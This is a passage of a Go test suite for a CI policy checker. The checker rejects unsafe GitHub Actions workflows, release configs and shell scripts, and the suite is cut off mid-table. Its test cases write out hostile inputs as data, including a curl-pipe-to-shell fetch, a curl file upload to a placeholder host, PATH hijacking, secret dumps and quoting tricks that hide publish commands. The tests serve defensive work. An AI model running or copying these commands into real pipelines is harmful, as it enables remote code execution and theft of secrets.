package main

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	"go.yaml.in/yaml/v3"

	"github.com/voxpupuli/vx-muro/internal/testenv"
)

func repoRoot() string {
	root, err := filepath.Abs("../..")
	Expect(err).NotTo(HaveOccurred())
	return root
}

func rulesOf(vs []violation) []string {
	set := map[string]bool{}
	for _, v := range vs {
		set[v.rule] = true
	}
	out := make([]string, 0, len(set))
	for r := range set {
		out = append(out, r)
	}
	sort.Strings(out)
	return out
}

// workflowDir returns a temp workflows directory holding the named files.
func workflowDir(files map[string]string) string {
	dir := GinkgoT().TempDir()
	for name, body := range files {
		Expect(os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600)).To(Succeed())
	}
	return dir
}

var _ = Describe("OKWorkflowPasses", func() {
	It("accepts fixtures/ok.yml", func() {
		Expect(CheckWorkflows("fixtures/ok.yml")).To(BeEmpty(), "ok.yml rejected")
	})
})

// Every violating fixture trips exactly its own rule, naming the file.
var _ = Describe("WorkflowFixtures", func() {
	DescribeTable("violating fixture trips exactly its own rule, naming the file",
		func(rule string) {
			file := "fixtures/" + rule + ".yml"
			vs := CheckWorkflows(file)
			Expect(rulesOf(vs)).To(Equal([]string{rule}), file)
			Expect(vs[0].String()).To(HavePrefix(file+":"), "violation does not name file")
			Expect(vs[0].String()).To(ContainSubstring(": "+rule+": "), "violation does not name rule")
		},
		Entry("write-permission", "write-permission"),
		Entry("job-write-permission", "job-write-permission"),
		Entry("tag-trigger", "tag-trigger"),
		Entry("release-trigger", "release-trigger"),
		Entry("missing-permissions", "missing-permissions"),
	)
})

// CheckScripts on real files; the rules themselves are in the ShellScanner table.
var _ = Describe("ShellFixtures", func() {
	check := func(name string) []violation {
		dir := GinkgoT().TempDir()
		Expect(os.WriteFile(filepath.Join(dir, name), []byte(mustRead("fixtures/shell/"+name)), 0o600)).To(Succeed())
		return CheckScripts(dir)
	}

	It("accepts ok.sh", func() {
		Expect(check("ok.sh")).To(BeEmpty(), "ok.sh rejected")
	})

	It("names the file and line of a violation", func() {
		vs := check("docker-push.sh")
		Expect(rulesOf(vs)).To(Equal([]string{"docker-push"}))
		Expect(vs[0].file).To(HaveSuffix("docker-push.sh"))
		Expect(vs[0].line).To(Equal(3), "want violation on line 3, got %v", vs[0])
	})
})

var _ = Describe("GoreleaserFixtures", func() {
	DescribeTable("fixture trips exactly its own rule, naming the file",
		func(file, rule string) {
			path := "fixtures/" + file + ".yaml"
			vs := CheckGoreleaser(path)
			Expect(rulesOf(vs)).To(Equal([]string{rule}), path)
			Expect(vs[0].String()).To(HavePrefix(path+":"), "violation does not name file")
		},
		Entry("goreleaser-release-enabled", "goreleaser-release-enabled", "release-enabled"),
		Entry("goreleaser-release-missing", "goreleaser-release-missing", "release-enabled"),
		Entry("goreleaser-signs-online", "goreleaser-signs-online", "signs-offline"),
		Entry("goreleaser-publisher", "goreleaser-publisher", "publisher"),
	)

	It("accepts the real .goreleaser.yaml", func() {
		Expect(CheckGoreleaser("../../.goreleaser.yaml")).To(BeEmpty(), "real .goreleaser.yaml rejected")
	})

	It("fails closed on a missing goreleaser file", func() {
		Expect(rulesOf(CheckGoreleaser("fixtures/does-not-exist.yaml"))).To(Equal([]string{"unreadable"}))
	})
})

type tcase struct {
	name string
	body any    // string, or func() string for text read at run time
	rule string // "" means must pass
}

// runCases registers one Entry per case: each body is written to
// dir/filename and the check must report exactly the rule. A body may be a
// string, or a func() string for text that must be read at run time.
func runCases(filename string, cases []tcase, check func(path string) []violation) {
	entries := make([]TableEntry, len(cases))
	for i, c := range cases {
		entries[i] = Entry(c.name, c.body, c.rule)
	}
	DescribeTable("case",
		func(body any, rule string) {
			path := filepath.Join(GinkgoT().TempDir(), filename)
			Expect(os.MkdirAll(filepath.Dir(path), 0o755)).To(Succeed())
			text, ok := body.(string)
			if !ok {
				text = body.(func() string)()
			}
			Expect(os.WriteFile(path, []byte(text), 0o600)).To(Succeed())
			got := rulesOf(check(path))
			if rule == "" {
				Expect(got).To(BeEmpty(), "want pass")
			} else {
				Expect(strings.Join(got, ",")).To(Equal(rule))
			}
		},
		entries,
	)
}

var sha = allowedActions["actions/checkout"]

// wf builds a workflow with the given steps under a read-only, PR-only header.
func wf(steps string) string {
	return "on:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n" + steps
}

var _ = Describe("WorkflowTriggersAndPermissions", func() {
	ro := "permissions: read-all\njobs: {}\n"
	runCases("w.yml", []tcase{
		{"push scalar fires on tags", "on: push\n" + ro, "tag-trigger"},
		{"push list fires on tags", "on: [push, pull_request]\n" + ro, "tag-trigger"},
		{"push without branches", "on:\n  push:\n    paths: ['a']\n" + ro, "tag-trigger"},
		{"push null", "on:\n  push:\n" + ro, "tag-trigger"},
		{"push tags-ignore", "on:\n  push:\n    tags-ignore: [x]\n" + ro, "tag-trigger"},
		{"push branches-ignore passes", "on:\n  push:\n    branches-ignore: [x]\n" + ro, ""},
		{"create event", "on: create\n" + ro, "tag-trigger"},
		{"registry_package", "on:\n  registry_package:\n" + ro, "release-trigger"},
		{"schedule", "on:\n  schedule:\n    - cron: '0 0 * * *'\n" + ro, "trigger-not-allowed"},
		{"workflow_run", "on:\n  workflow_run:\n    workflows: [x]\n" + ro, "trigger-not-allowed"},
		{"repository_dispatch", "on: repository_dispatch\n" + ro, "trigger-not-allowed"},
		{"pull_request_target", "on: pull_request_target\n" + ro, "trigger-not-allowed"},
		{"workflow_dispatch with inputs", "on:\n  workflow_dispatch:\n    inputs:\n      cmd:\n        type: string\n" + ro, "trigger-not-allowed"},
		{"workflow_dispatch plain passes", "on: workflow_dispatch\n" + ro, ""},
		{"no on", ro, "trigger-not-allowed"},
		{"write-all scalar", "on: pull_request\npermissions: write-all\njobs: {}\n", "write-permission"},
		{"unknown permission value", "on: pull_request\npermissions:\n  contents: write-ish\njobs: {}\n", "write-permission"},
		{"empty permissions passes", "on: pull_request\npermissions: {}\njobs: {}\n", ""},
		{"job write-all", "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    permissions: write-all\n    steps: []\n", "job-write-permission"},
		{"anchored write permission", "on: pull_request\npermissions: &p\n  contents: read\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    permissions: &w\n      contents: write\n    steps: []\n  k:\n    runs-on: ubuntu-24.04\n    permissions: *w\n    steps: []\n", "job-write-permission"},
		{"duplicate permissions key", "on: pull_request\npermissions:\n  contents: read\npermissions: write-all\njobs: {}\n", "duplicate-key"},
		{"duplicate nested key", wf("      - run: task lint\n        run: docker push x\n"), "duplicate-key"},
		{"invalid yaml", "on: [unterminated\n", "unreadable"},
		{"non-mapping root", "- a\n- b\n", "unreadable"},
	}, CheckWorkflows)
})

var _ = Describe("WorkflowRunAllowList", func() {
	run := func(cmd string) string {
		return wf("      - run: |\n          " + strings.ReplaceAll(cmd, "\n", "\n          ") + "\n")
	}
	runCases("w.yml", []tcase{
		{"task target", run("task lint"), ""},
		{"FIPS test and integration targets", run("task test:fips\ntask integration:fips"), ""},
		{"FIPS variable on the command line", run("task test FIPS=1"), "run-not-allowed"},
		{"matrix value in a run line", run("task test ${{ matrix.crypto }}"), "expression-not-allowed,run-not-allowed"},
		{"several targets", run("task tools release:snapshot artifacts:test"), ""},
		{"release test target", run("task release:test"), ""},
		{"sudo task", run("sudo task artifacts:systemd"), ""},
		{"install task", run("go install github.com/go-task/task/v3/cmd/task@v3.55.0"), ""},
		{"podman-compose through its task", run("task tools:podman-compose"), ""},
		{"pipx, even at a pinned version", run("pipx install podman-compose==1.6.0"), "run-not-allowed"},
		{"pip install in a run line", run("pip install --require-hashes -r .taskfiles/podman-compose-requirements.txt"), "run-not-allowed"},
		{"comment lines", run("# docker push x\ntask lint # docker push y"), ""},
		{"integration images up and down", run("task integration:up\ntask integration:down"), ""},
		{"systemd line with the caller's PATH", run("sudo --preserve-env=MODE,VARIANTS env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd"), ""},
		{"systemd line, unquoted PATH", run("sudo --preserve-env=MODE,VARIANTS env PATH=$PATH VXM_SYSTEMD_TEST=1 task artifacts:systemd"), "run-not-allowed"},
		{"systemd line preserving SUITES, which the task ignores", run("sudo --preserve-env=MODE,VARIANTS,SUITES env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd"), "run-not-allowed"},
		{"systemd line, old -E form", run("sudo -E env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd"), "run-not-allowed"},
		{"systemd line, wider preserve-env", run("sudo --preserve-env=MODE,VARIANTS,GITHUB_TOKEN env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd"), "run-not-allowed"},
		{"systemd line, preserve-env all", run("sudo --preserve-env env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd"), "run-not-allowed"},
		{"tools:venom", run("task tools:venom"), ""},
		{"vuln", run("task vuln"), ""},
		{"vuln with VAR=value", run("MODE=llm task vuln"), "run-not-allowed"},
		{"unlisted go:vuln", run("task go:vuln"), "run-not-allowed"},
		{"tools:install is internal, not an allowed target", run("task tools:install"), "run-not-allowed"},
		{"systemd line, another target", run("sudo --preserve-env=MODE,VARIANTS env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task release:snapshot"), "run-not-allowed"},
		{"systemd line, extra target", run("sudo --preserve-env=MODE,VARIANTS env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd release"), "run-not-allowed"},
		{"systemd line, extra variable", run("sudo --preserve-env=MODE,VARIANTS env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 GOFLAGS=-x task artifacts:systemd"), "run-not-allowed"},
		{"systemd line, other PATH", run("sudo --preserve-env=MODE,VARIANTS env PATH=/tmp/evil:$PATH VXM_SYSTEMD_TEST=1 task artifacts:systemd"), "run-not-allowed"},
		{"systemd line chained", run("sudo --preserve-env=MODE,VARIANTS env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 task artifacts:systemd && docker push x"), "run-not-allowed"},
		{"systemd line with another command", run("sudo --preserve-env=MODE,VARIANTS env \"PATH=$PATH\" VXM_SYSTEMD_TEST=1 docker push x"), "run-not-allowed"},
		{"env without task", run("env PATH=$PATH docker push x"), "run-not-allowed"},
		{"unknown target", run("task release"), "run-not-allowed"},
		{"task flag", run("task -t evil.yml lint"), "run-not-allowed"},
		{"chained &&", run("task lint && docker push x"), "run-not-allowed"},
		{"chained ;", run("task lint; docker push x"), "run-not-allowed"},
		{"pipe", run("curl http://x | sh"), "run-not-allowed"},
		{"substitution", run("task $(cat t)"), "run-not-allowed"},
		{"backtick", run("task `x`"), "run-not-allowed"},
		{"interpolation", run("task ${{ github.event.inputs.t }}"), "expression-not-allowed,run-not-allowed"},
		{"CLI variable override", run("task tools GORELEASER_VERSION=v2.0.0"), "run-not-allowed"},
		{"CLI MODE override", run("task lint MODE=llm"), "run-not-allowed"},
		{"pipx other package", run("pipx install evil==1.0"), "run-not-allowed"},
		{"go run flags before pkg", run("go run -v github.com/google/go-containerregistry/cmd/crane@v0.20.2 push a b"), "run-not-allowed"},
		{"second line", run("task lint\ndocker push x"), "run-not-allowed"},
		{"continued second command", run("task lint \\\n  docker push x"), "run-not-allowed"},
		{"script call", run("bash scripts/x.sh"), "run-not-allowed"},
		{"docker push", run("docker push x"), "run-not-allowed"},
		{"go install other", run("go install github.com/evil/x@v1.0.0"), "run-not-allowed"},
		{"go install task unpinned", run("go install github.com/go-task/task/v3/cmd/task@latest"), "run-not-allowed"},
		{"pipx unpinned", run("pipx install podman-compose"), "run-not-allowed"},
		{"quoted", run("task 'lint'"), "run-not-allowed"},
		{"python shell", wf("      - shell: python\n        run: task lint\n"), "run-not-allowed"},
		{"bash shell passes", wf("      - shell: bash\n        run: task lint\n"), ""},
		{"run not a string", wf("      - run: [task, lint]\n"), "run-not-allowed"},
	}, CheckWorkflows)
})

// The one matrix a job may have is crypto: [standard, fips], selecting between
// two literal task names with an if: on the matrix value.
var _ = Describe("WorkflowCryptoMatrix", func() {
	job := func(strategy, steps string) string {
		return "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: ubuntu-24.04\n" + strategy + "    steps:\n" + steps
	}
	const crypto = "    strategy:\n      matrix:\n        crypto: [standard, fips]\n"
	both := "      - if: matrix.crypto == 'standard'\n        run: task test\n      - if: matrix.crypto == 'fips'\n        run: task test:fips\n"
	runCases("w.yml", []tcase{
		{"crypto matrix with two literal tasks", job(crypto, both), ""},
		{"crypto matrix, block sequence", job("    strategy:\n      matrix:\n        crypto:\n          - standard\n          - fips\n", both), ""},
		{"if on the matrix value, expression braces", job(crypto, "      - if: ${{ matrix.crypto == 'fips' }}\n        run: task test:fips\n"), ""},
		{"other matrix key", job("    strategy:\n      matrix:\n        crypto: [standard, fips]\n        os: [ubuntu-24.04]\n", both), "key-not-allowed"},
		{"matrix without crypto", job("    strategy:\n      matrix:\n        os: [ubuntu-24.04]\n", both), "key-not-allowed,matrix-not-allowed"},
		{"empty matrix", job("    strategy:\n      matrix: {}\n", both), "matrix-not-allowed"},
		{"matrix include", job("    strategy:\n      matrix:\n        crypto: [standard, fips]\n        include:\n          - crypto: fips\n            os: x\n", both), "key-not-allowed"},
		{"matrix exclude", job("    strategy:\n      matrix:\n        crypto: [standard, fips]\n        exclude:\n          - crypto: fips\n", both), "key-not-allowed"},
		{"strategy fail-fast false", job("    strategy:\n      fail-fast: false\n      matrix:\n        crypto: [standard, fips]\n", both), ""},
		{"strategy fail-fast true", job("    strategy:\n      fail-fast: true\n      matrix:\n        crypto: [standard, fips]\n", both), "matrix-not-allowed"},
		{"strategy fail-fast by expression", job("    strategy:\n      fail-fast: ${{ inputs.f }}\n      matrix:\n        crypto: [standard, fips]\n", both), "expression-not-allowed,matrix-not-allowed"},
		{"fips leg runs the standard task", job(crypto, "      - if: matrix.crypto == 'fips'\n        run: task test\n"), "run-not-allowed"},
		{"standard leg runs the fips task", job(crypto, "      - if: matrix.crypto == 'standard'\n        run: task integration:fips\n"), "run-not-allowed"},
		{"fips leg runs a shared task", job(crypto, "      - if: matrix.crypto == 'fips'\n        run: task tools\n"), "run-not-allowed"},
		{"fips leg mixes tasks", job(crypto, "      - if: matrix.crypto == 'fips'\n        run: task test:fips test\n"), "run-not-allowed"},
		{"fips leg, expression braces, standard task", job(crypto, "      - if: ${{ matrix.crypto == 'fips' }}\n        run: task test\n"), "run-not-allowed"},
		{"fips leg with failure()", job(crypto, "      - if: failure() && matrix.crypto == 'fips'\n        run: task integration:fips\n"), ""},
		{"fips task without a leg", job(crypto, "      - run: task test:fips\n"), "run-not-allowed"},
		{"standard task without a leg", job(crypto, "      - run: task test\n"), "run-not-allowed"},
		{"integration without a leg", job(crypto, "      - run: task integration\n"), "run-not-allowed"},
		{"sudo integration:fips without a leg", job(crypto, "      - run: sudo task integration:fips\n"), "run-not-allowed"},
		{"crypto task under a non-leg if", job(crypto, "      - if: always()\n        run: task lint test\n"), "run-not-allowed"},
		{"shared task without a leg passes", job(crypto, "      - run: task tools\n      - run: task lint\n"), ""},
		{"crypto task outside a matrix job passes", wf("      - run: task test:fips\n      - run: task integration\n"), ""},
		{"negated leg", job(crypto, "      - if: matrix.crypto != 'fips'\n        run: task test:fips\n"), "expression-not-allowed,run-not-allowed"},
		{"negated by !()", job(crypto, "      - if: \"!(matrix.crypto == 'fips')\"\n        run: task test:fips\n"), "expression-not-allowed,run-not-allowed"},
		{"leg ored with another condition", job(crypto, "      - if: matrix.crypto == 'fips' || true\n        run: task test:fips\n"), "expression-not-allowed,run-not-allowed"},
		{"leg value not in the matrix", job(crypto, "      - if: matrix.crypto == 'evil'\n        run: task test\n"), "expression-not-allowed,run-not-allowed"},
		{"strategy max-parallel", job("    strategy:\n      max-parallel: 1\n      matrix:\n        crypto: [standard, fips]\n", both), "key-not-allowed"},
		{"strategy without matrix", job("    strategy: {}\n", both), "matrix-not-allowed"},
		{"crypto reordered", job("    strategy:\n      matrix:\n        crypto: [fips, standard]\n", both), "matrix-not-allowed"},
		{"crypto third value", job("    strategy:\n      matrix:\n        crypto: [standard, fips, evil]\n", both), "matrix-not-allowed"},
		{"crypto single value", job("    strategy:\n      matrix:\n        crypto: [fips]\n", both), "matrix-not-allowed"},
		{"crypto one joined value", job("    strategy:\n      matrix:\n        crypto: [\"standard,fips\"]\n", both), "matrix-not-allowed"},
		{"crypto scalar", job("    strategy:\n      matrix:\n        crypto: standard\n", both), "matrix-not-allowed"},
		{"crypto by expression", job("    strategy:\n      matrix:\n        crypto: ${{ fromJSON(inputs.m) }}\n", both), "expression-not-allowed,matrix-not-allowed"},
		{"matrix by expression", job("    strategy:\n      matrix: ${{ fromJSON(inputs.m) }}\n", both), "expression-not-allowed,matrix-not-allowed"},
		{"if on another matrix key", job(crypto, "      - if: matrix.os == 'x'\n        run: task test\n"), "expression-not-allowed,run-not-allowed"},
		{"if on a matrix property", job(crypto, "      - if: matrix.crypto.x == 'x'\n        run: task test\n"), "expression-not-allowed,run-not-allowed"},
		{"matrix value in env", job(crypto, "      - run: task test\n        env:\n          MODE: ${{ matrix.crypto }}\n"), "expression-not-allowed,run-not-allowed"},
		{"matrix value in with", job(crypto, "      - uses: actions/checkout@"+sha+"\n        with:\n          persist-credentials: false\n          fetch-depth: ${{ matrix.crypto }}\n"), "expression-not-allowed"},
		{"publish step beside the matrix", job(crypto, both+"      - run: docker push x\n"), "run-not-allowed"},
		{"release target beside the matrix", job(crypto, both+"      - run: task release\n"), "run-not-allowed"},
		{"write permission on a matrix job", job(crypto+"    permissions:\n      contents: write\n", both), "job-write-permission"},
		{"self-hosted runner on a matrix job", strings.Replace(job(crypto, both), "ubuntu-24.04", "self-hosted", 1), "runs-on-not-allowed"},
	}, CheckWorkflows)
})

var _ = Describe("WorkflowUsesAllowList", func() {
	uses := func(u string) string { return wf("      - uses: " + u + "\n") }
	// checkout must also set persist-credentials: false (the
	// `CheckoutCredentials` specs).
	checkout := func(ref string) string { return uses(ref + "\n        with:\n          persist-credentials: false") }
	other := strings.Repeat("a", 40)
	runCases("w.yml", []tcase{
		{"checkout pinned", checkout("actions/checkout@" + sha + " # v7.0.1"), ""},
		{"checkout by tag", checkout("actions/checkout@v4"), "action-not-allowed"},
		{"checkout wrong sha", checkout("actions/checkout@" + other), "action-not-allowed"},
		{"checkout no ref", checkout("actions/checkout"), "action-not-allowed"},
		{"pinned sha of another action", uses("actions/setup-go@" + sha), "action-not-allowed"},
		{"remote reusable workflow", uses("owner/repo/.github/workflows/ship.yml@" + other), "action-not-allowed"},
		{"docker image", uses("docker://docker:cli"), "action-not-allowed"},
		{"local action", uses("./.github/actions/x"), "action-not-allowed"},
		{"cosign installer", uses("sigstore/cosign-installer@" + other), "action-not-allowed"},
		{"github-script", uses("actions/github-script@" + other), "action-not-allowed"},
		{"pages deploy", uses("JamesIves/github-pages-deploy-action@" + other), "action-not-allowed"},
		{"release action", uses("softprops/action-gh-release@" + other), "action-not-allowed"},
		{"attest action", uses("actions/attest-build-provenance@" + other), "action-not-allowed"},
		{"goreleaser action", uses("goreleaser/goreleaser-action@" + other), "action-not-allowed"},
		{"job-level reusable workflow", "on: pull_request\npermissions: read-all\njobs:\n  j:\n    uses: ./.github/workflows/x.yml\n", "action-not-allowed,runs-on-not-allowed"},
		{"job-level uses of a pinned action", "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    uses: actions/checkout@" + sha + "\n", "action-not-allowed"},
		{"job-level uses on a self-hosted runner", "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: self-hosted\n    uses: actions/checkout@" + sha + "\n", "action-not-allowed,runs-on-not-allowed"},
	}, CheckWorkflows)
})

// actions/checkout must say persist-credentials: false: otherwise it leaves
// the job's token in .git/config for every later step.
var _ = Describe("CheckoutCredentials", func() {
	co := "      - uses: actions/checkout@" + sha + "\n"
	runCases("w.yml", []tcase{
		{"persist-credentials false passes", wf(co + "        with:\n          persist-credentials: false\n          fetch-depth: 1\n"), ""},
		{"no with", wf(co), "with-not-allowed"},
		{"with only fetch-depth", wf(co + "        with:\n          fetch-depth: 1\n"), "with-not-allowed"},
		{"persist-credentials true", wf(co + "        with:\n          persist-credentials: true\n"), "with-not-allowed"},
		{"persist-credentials by expression", wf(co + "        with:\n          persist-credentials: ${{ github.ref }}\n"), "expression-not-allowed"},
		{"in a matrix job", "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    strategy:\n      matrix:\n        crypto: [standard, fips]\n    steps:\n" + co, "with-not-allowed"},
	}, CheckWorkflows)
})

var _ = Describe("WorkflowSecretsAndVars", func() {
	env := func(v string) string { return wf("      - run: task lint\n        env:\n          MODE: " + v + "\n") }
	runCases("w.yml", []tcase{
		{"GITHUB_TOKEN outside if", env("${{ secrets.GITHUB_TOKEN }}"), "secret-ref"},
		{"bare secrets", env("${{ secrets }}"), "secret-ref"},
		{"secrets in expression", env("${{ secrets || 'x' }}"), "secret-ref"},
		{"bare vars", env("${{ vars }}"), "vars-ref"},

		{"other secret", env("${{ secrets.REGISTRY_PASSWORD }}"), "secret-ref"},
		{"secrets index", env("${{ secrets['X'] }}"), "secret-ref"},
		{"toJSON secrets", env("${{ toJSON(secrets) }}"), "secret-ref"},
		{"vars", env("${{ vars.TOKEN }}"), "vars-ref"},
		{"vars index", env("${{ vars['TOKEN'] }}"), "vars-ref"},
		{"secrets inherit", "on: pull_request\npermissions: read-all\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    secrets: inherit\n    steps: []\n", "secret-ref"},
		{"prose mentioning secrets passes", wf("      - name: no secrets here (really)\n        run: task lint\n"), ""},
	}, CheckWorkflows)
})

// Each case is a way to hide a publishing command from a text scan. The
// scanner must see through all of them; the last group must stay allowed.
var _ = Describe("ShellScanner", func() {
	cases := []tcase{
		{"goreleaser release alias r", "goreleaser r --clean\n", "goreleaser-release"},
		{"goreleaser without a subcommand", "goreleaser --clean\n", "goreleaser-release"},
		{"go run goreleaser without a subcommand", "go run github.com/goreleaser/goreleaser/v2@v2.20.6 --clean\n", "goreleaser-release"},
		{"snapshot=false without a subcommand", "goreleaser --snapshot=false\n", "goreleaser-release"},
		{"snapshot as flag value without a subcommand", "goreleaser --release-notes --snapshot\n", "goreleaser-release"},
		{"subcommand name as flag value", "goreleaser --skip check --clean\n", "goreleaser-release"},
		{"snapshot as flag value", "goreleaser release --clean --release-notes --snapshot\n", "goreleaser-release"},
		{"snapshot in comment", "goreleaser release --clean # --snapshot\n", "goreleaser-release"},
		{"snapshot in quoted comment text", "goreleaser release --clean \"# --snapshot\"\n", "goreleaser-release"},
		// The shell does not continue a comment: the line after it is a command of its own.
		{"snapshot after a comment ending in a backslash", "goreleaser release --clean # --fail-fast \\\n  --snapshot\n", "goreleaser-release"},
		{"snapshot after a continuation and a comment ending in a backslash", "goreleaser release \\\n  --clean \\\n  # --fail-fast \\\n  --snapshot\n", "goreleaser-release"},
		{"snapshot after a lone # and backslash", "goreleaser release --clean #\\\n--snapshot\n", "goreleaser-release"},
		{"snapshot after a comment in a substitution", "x=$(goreleaser release --clean # y \\\n  --snapshot)\n", "goreleaser-release"},
		{"snapshot after a comment in a heredoc", "bash <<'EOF'\ngoreleaser release --clean # y \\\n  --snapshot\nEOF\n", "goreleaser-release"},
		{"ko push=false after a comment ending in a backslash", "ko build ./cmd/x # --bare \\\n  --push=false\n", "registry-push"},
		{"curl -G after a comment ending in a backslash", "curl -d @f https://x.invalid/f # -s \\\n  -G\n", "http-upload"},
		{"command after a comment ending in a backslash", "true # x \\\ndocker push x\n", "docker-push"},
		{"continued snapshot, ko and curl pass", "goreleaser release \\\n  --clean \\\n  --snapshot\nko build ./cmd/x \\\n  --push=false\ncurl -d @f https://x.invalid/f \\\n  -G\n", ""},
		{"continuation after a quoted hash", "docker build --label \"a # b\" \\\n  --push .\n", "docker-push"},
		{"continuation on the line after a comment passes", "true # x \\\ngoreleaser release --clean \\\n  --snapshot\n", ""},
		// "x:1\<newline># y" is the word "x:1#" and "y": no comment, so the line goes on.
		{"continuation inside a word before a hash", "docker build -t r/x:1\\\n# y \\\n--push .\n", "docker-push"},
		{"comment ending in a backslash after an escaped backslash", "ko build ./cmd/x \\\\\n# y \\\n--push=false\n", "registry-push"},
		// These hold no comment, though a # stands after a space: the line goes on.
		{"continuation after a hash in nested quotes", "docker build --label \"${L:-\"a # b\"}\" \\\n--push .\n", "docker-push"},
		{"continuation after a hash in an expansion", "docker build --label ${L:-a # b} \\\n--push .\n", "docker-push"},
		{"continuation after a hash in $'' quotes", "docker build --label $'it\\'s # b' \\\n--push .\n", "docker-push"},
		{"continuation after a hash in a replacement", "docker build ${a[@]/ #/x} \\\n--push .\n", "docker-push"},
		{"continuation after an escaped space before a hash", "docker build -t r/x\\ \\\n# y \\\n--push .\n", "docker-push"},
		{"continuation inside a word, an empty line, then a hash", "docker build -t r/x:1\\\n\\\n# y \\\n--push .\n", "docker-push"},
		{"continuation after an escaped backslash before a hash", "docker build -t r/x:1\\\\\\\n# y \\\n--push .\n", "docker-push"},
		{"continuation after a substitution before a hash", "docker build -t $(echo r)\\\n# y \\\n--push .\n", "docker-push"},
		{"continuation after a substitution and a hash in an expansion", "docker build -t $(echo r) --label ${L:-a # b} \\\n--push .\n", "docker-push"},
		// An escaped backslash continues nothing: the line after it is a command of its own.
		{"ko push=false, indented, after an escaped backslash", "ko build ./cmd/x \\\\\n  --push=false\n", "registry-push"},
		{"curl -G, indented, after an escaped backslash", "curl -d @f https://x.invalid/f \\\\\n  -G\n", "http-upload"},
		{"snapshot, indented, after an escaped backslash", "goreleaser release --clean \\\\\n  --snapshot\n", "goreleaser-release"},
		{"continuation after an escaped backslash passes", "ko build ./cmd/x \\\\\\\n  --push=false\n", ""},
		{"snapshot=false", "goreleaser release --snapshot=false\n", "goreleaser-release"},
		{"goreleaser publish", "goreleaser publish\n", "goreleaser-release"},
		{"goreleaser continue", "goreleaser continue\n", "goreleaser-release"},
		{"goreleaser announce", "goreleaser announce\n", "goreleaser-release"},
		{"go run goreleaser", "go run github.com/goreleaser/goreleaser/v2@v2.20.6 release --clean\n", "goreleaser-release"},
		{"goreleaser config flag", "goreleaser release --snapshot --clean -f other.yaml\n", "goreleaser-config"},
		{"goreleaser config long, separate", "goreleaser release --snapshot --clean --config other.yaml\n", "goreleaser-config"},
		{"goreleaser config long", "goreleaser check --config=other.yaml\n", "goreleaser-config"},
		{"goreleaser config attached", "goreleaser release --snapshot --clean -fother.yaml\n", "goreleaser-config"},
		{"goreleaser --fail-fast passes", "goreleaser release --fail-fast --snapshot --clean\n", ""},
		{"go run cosign", "go run github.com/sigstore/cosign/v3/cmd/cosign@v3.1.7 sign-blob x\n", "cosign-tlog"},
		{"cosign sign", "cosign sign img\n", "cosign-tlog"},
		{"cosign attest", "cosign attest --predicate p img\n", "cosign-tlog"},
		{"sign-blob without config", "cosign sign-blob --key k x\n", "cosign-tlog"},
		{"sign-blob twice config", "cosign sign-blob --key k --signing-config=packaging/cosign/offline-signing-config.json --signing-config=other.json x\n", "cosign-tlog"},
		{"sign-blob tlog-upload", "cosign sign-blob --key k --signing-config=packaging/cosign/offline-signing-config.json --tlog-upload=true x\n", "cosign-tlog"},
		{"sign-blob no key", "cosign sign-blob --signing-config=packaging/cosign/offline-signing-config.json x\n", "cosign-tlog"},
		{"docker push", "docker push x\n", "docker-push"},
		{"nerdctl push", "nerdctl push x\n", "docker-push"},
		{"buildctl push", "buildctl build --output type=image,push=true\n", "docker-push"},
		{"env prefix", "FOO=1 sudo -E env X=1 podman push x\n", "docker-push"},
		{"continuation", "docker \\\n  push x\n", "docker-push"},
		{"quoted word", "docker \"push\" x\n", "docker-push"},
		{"after quoted hash", "echo \"x # y\"; docker push z\n", "docker-push"},
		{"in then branch", "if true; then docker push x; fi\n", "docker-push"},
		{"buildx output registry", "docker buildx build -o type=registry,name=x .\n", "docker-push"},
		{"buildx output=", "docker buildx build --output=type=image,push=true .\n", "docker-push"},
		{"buildx --push", "docker buildx build --push .\n", "docker-push"},
		{"imagetools create", "docker buildx imagetools create -t a b\n", "docker-push"},
		{"buildah push", "buildah push x docker://y\n", "docker-push"},
		{"go run flags before package", "go run -v github.com/google/go-containerregistry/cmd/crane@v0.20.2 push a b\n", "registry-push"},
		{"go run -C dir package", "go run -C sub github.com/google/go-containerregistry/cmd/crane@v0.20.2 push a b\n", "registry-push"},
		{"backslash-escaped name", "do\\cker push x\n", "docker-push"},
		{"quote-split name", "\"dock\"er push x\n", "docker-push"},
		{"podman-compose push", "podman-compose -f compose.yml push\n", "docker-push"},
		{"docker-compose push", "docker-compose push\n", "docker-push"},
		{"docker compose push", "docker compose push\n", "docker-push"},
		{"podman compose push", "podman compose push\n", "docker-push"},
		{"docker compose publish", "docker compose -f c.yml publish r/app:v1\n", "docker-push"},
		{"podman compose publish", "podman compose publish r/app\n", "docker-push"},
		{"docker-compose publish", "docker-compose publish r/app\n", "docker-push"},
		{"podman-compose publish", "podman-compose -f c.yml publish r/app\n", "docker-push"},
		{"docker run --publish passes", "docker run --publish 80:80 img\ndocker compose up -d\n", ""},
		{"task -t non-default", "task -t ci.yml build\n", "task-taskfile"},
		{"task -tFILE", "task -tci.yml build\n", "task-taskfile"},
		{"task -t=FILE", "task -t=ci.yml build\n", "task-taskfile"},
		{"task --taskfile FILE", "task --taskfile x/ci.taskfile.yml build\n", "task-taskfile"},
